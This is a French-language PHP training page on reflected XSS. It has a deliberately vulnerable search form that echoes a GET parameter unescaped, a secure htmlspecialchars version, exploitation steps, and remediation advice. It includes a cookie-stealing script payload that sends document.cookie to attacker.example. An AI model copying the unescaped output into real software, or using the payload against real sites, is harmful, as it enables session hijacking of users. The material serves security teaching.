<?php
// =============================================
// XSS REFLECTED — Demo vulnérable intentionnelle
// =============================================

// DÉMO VULNÉRABLE : on affiche le paramètre sans échappement
$vuln_result = null;
$safe_result  = null;

if (isset($_GET['vuln_search'])) {
    // ⚠️ VOLONTAIREMENT VULNÉRABLE
    $vuln_result = $_GET['vuln_search'];
}

if (isset($_GET['safe_search'])) {
    // ✅ VERSION SÉCURISÉE
    $safe_result = htmlspecialchars($_GET['safe_search'], ENT_QUOTES, 'UTF-8');
}
?>

<div class="page-header">
    <span class="page-label">Failles Web — OWASP A03:2021</span>
    <h1 class="page-title">XSS Reflected</h1>
    <p class="page-desc">
        Le Cross-Site Scripting réfléchi se produit lorsqu'une application web inclut dans sa réponse
        des données non validées provenant de la requête HTTP courante.
    </p>
</div>

<!-- DEFINITION XSS -->
<div class="section">
    <div class="section-title">Qu'est-ce que le XSS ?</div>
    <div class="theory-box">
        <p>
            Le <strong>Cross-Site Scripting (XSS)</strong> est une famille de failles d'injection qui permet à un attaquant
            d'injecter du code JavaScript malveillant dans une page web consultée par d'autres utilisateurs.
            Le navigateur de la victime exécute ce script comme s'il provenait du site légitime,
            lui donnant accès aux cookies, au localStorage, au DOM et aux actions de l'utilisateur.
        </p>
        <p style="margin-top:10px;">
            Il existe trois variantes principales : <strong>Reflected</strong> (payload dans l'URL, exécuté immédiatement),
            <strong>Stored</strong> (payload sauvegardé en base, exécuté pour chaque visiteur)
            et <strong>DOM-based</strong> (manipulation directe du DOM côté client).
            Cette page couvre le XSS <strong>Reflected</strong>.
        </p>
    </div>
</div>

<!-- THEORIE -->
<div class="section">
    <div class="section-title">Théorie</div>
    <div class="theory-box">
        <h2>🧠 Comment ça fonctionne</h2>
        <p>
            Une application <strong>reflète</strong> une entrée utilisateur directement dans le HTML sans l'échapper.
            Un attaquant crée une URL piégée contenant du code JavaScript.
            Lorsqu'une victime clique sur ce lien, le navigateur exécute le script dans le contexte du site cible.
        </p>
        <ul>
            <li>Aucune persistance en base de données (contrairement au XSS Stored)</li>
            <li>Nécessite de <strong>faire cliquer la victime</strong> sur un lien malveillant</li>
            <li>Peut voler les cookies de session, rediriger vers un phishing, keylogger...</li>
            <li>Classé <strong>OWASP A03:2021</strong> — Injection</li>
        </ul>
    </div>
</div>

<!-- DEMO VULNERABLE -->
<div class="section" id="demo-vuln">
    <div class="section-title">Démonstration — Version vulnérable</div>

    <div class="alert alert-danger">
        <span class="alert-icon">💀</span>
        <div>Cette démo est <strong>intentionnellement vulnérable</strong>. Essayez le payload : <code>&lt;script&gt;alert('XSS!')&lt;/script&gt;</code></div>
    </div>

    <div class="demo-zone">
        <div class="demo-header">
            <span class="demo-badge">Démo vulnérable</span>
            <span class="demo-warning">⚠️ Faille active</span>
        </div>
        <div class="demo-body">
            <form class="demo-form" method="GET" action="#demo-vuln">
                <input type="hidden" name="page" value="xss-reflected">
                <div class="form-group">
                    <label class="form-label">Recherche (non sécurisée)</label>
                    <input type="text" name="vuln_search" class="form-input"
                           placeholder="Essayez : <script>alert('XSS!')</script>"
                           value="<?= isset($_GET['vuln_search']) ? $_GET['vuln_search'] : '' ?>">
                </div>
                <div>
                    <button type="submit" class="btn btn-danger">🔍 Rechercher (vulnérable)</button>
                </div>
            </form>

            <?php if ($vuln_result !== null): ?>
            <div class="result-box result-danger" style="margin-top:16px;">
                <div class="text-mono" style="font-size:12px;color:var(--text-dim);margin-bottom:6px;">Résultat de la recherche :</div>
                <!-- ⚠️ VULNÉRABLE : pas d'échappement -->
                <div>Vous avez cherché : <?= $vuln_result ?></div>
            </div>
            <?php endif; ?>
        </div>
    </div>
</div>

<!-- DEMO SECURISEE -->
<div class="section" id="demo-safe">
    <div class="section-title">Démonstration — Version sécurisée</div>
    <div class="demo-zone">
        <div class="demo-header">
            <span class="demo-badge" style="color:var(--green);">Démo sécurisée</span>
            <span style="font-family:var(--font-mono);font-size:10px;color:var(--green);background:rgba(34,211,160,.1);border:1px solid rgba(34,211,160,.25);padding:3px 10px;border-radius:20px;">✅ Protégé</span>
        </div>
        <div class="demo-body">
            <form class="demo-form" method="GET" action="#demo-safe">
                <input type="hidden" name="page" value="xss-reflected">
                <div class="form-group">
                    <label class="form-label">Recherche (sécurisée)</label>
                    <input type="text" name="safe_search" class="form-input"
                           placeholder="Même payload, aucun effet"
                           value="<?= isset($_GET['safe_search']) ? htmlspecialchars($_GET['safe_search'], ENT_QUOTES, 'UTF-8') : '' ?>">
                </div>
                <div>
                    <button type="submit" class="btn btn-success">🔍 Rechercher (sécurisé)</button>
                </div>
            </form>
            <?php if ($safe_result !== null): ?>
            <div class="result-box result-success" style="margin-top:16px;">
                <div class="text-mono" style="font-size:12px;color:var(--text-dim);margin-bottom:6px;">Résultat de la recherche :</div>
                <!-- ✅ SÉCURISÉ : htmlspecialchars -->
                <div>Vous avez cherché : <?= $safe_result ?></div>
            </div>
            <?php endif; ?>
        </div>
    </div>
</div>

<!-- EXPLOITATION -->
<div class="section">
    <div class="section-title">Comment exploiter cette faille</div>
    <div class="exploit-steps">
        <div class="exploit-step">
            <div class="exploit-step-num">1</div>
            <div class="exploit-step-content">
                <strong>Identifier le point d'injection</strong><br>
                Repérer un paramètre GET/POST dont la valeur est affichée dans la page. Tester avec <code>&lt;b&gt;test&lt;/b&gt;</code> : si le texte est en gras, le HTML est interprété.
            </div>
        </div>
        <div class="exploit-step">
            <div class="exploit-step-num">2</div>
            <div class="exploit-step-content">
                <strong>Voler le cookie de session</strong><br>
                Injecter : <code>&lt;script&gt;document.location='https://attacker.example/?c='+document.cookie&lt;/script&gt;</code>. L'attaquant récupère le cookie sur son serveur.
            </div>
        </div>
        <div class="exploit-step">
            <div class="exploit-step-num">3</div>
            <div class="exploit-step-content">
                <strong>Construire l'URL piégée</strong><br>
                Encoder le payload et le partager à une victime via phishing email, SMS... La victime clique, son navigateur exécute le script <em>sur le domaine légitime</em>.
            </div>
        </div>
        <div class="exploit-step">
            <div class="exploit-step-num">4</div>
            <div class="exploit-step-content">
                <strong>Usurper la session</strong><br>
                Avec le cookie récupéré, l'attaquant peut se connecter en tant que la victime sans connaître son mot de passe.
            </div>
        </div>
    </div>
</div>

<!-- CODE COMPARE -->
<div class="section">
    <div class="section-title">Code vulnérable vs code sécurisé</div>
    <div class="code-compare">
        <div class="code-panel">
            <div class="code-panel-header vuln">💀 Vulnérable</div>
            <pre><code class="language-php">&lt;?php
// ⚠️ Affichage direct sans échappement
$search = $_GET['search'];

echo "Résultats pour : " . $search;

// L'attaquant injecte :
// ?search=&lt;script&gt;alert(document.cookie)&lt;/script&gt;
</code></pre>
        </div>
        <div class="code-panel">
            <div class="code-panel-header safe">✅ Sécurisé</div>
            <pre><code class="language-php">&lt;?php
// ✅ Échappement avec htmlspecialchars
$search = htmlspecialchars(
    $_GET['search'] ?? '',
    ENT_QUOTES | ENT_HTML5,
    'UTF-8'
);

echo "Résultats pour : " . $search;

// &lt;script&gt; devient &amp;lt;script&amp;gt;
// Le navigateur n'exécute rien
</code></pre>
        </div>
    </div>

    <div class="theory-box mt-4">
        <h2>🛡️ Parade complète</h2>
        <ul>
            <li>Toujours échapper avec <code>htmlspecialchars($val, ENT_QUOTES, 'UTF-8')</code></li>
            <li>Définir l'en-tête <code>Content-Security-Policy</code> pour bloquer les scripts inline</li>
            <li>Utiliser le flag <code>HttpOnly</code> sur les cookies pour les rendre inaccessibles via JavaScript</li>
            <li>Valider et rejeter les entrées qui ne correspondent pas au format attendu</li>
        </ul>
    </div>
</div>
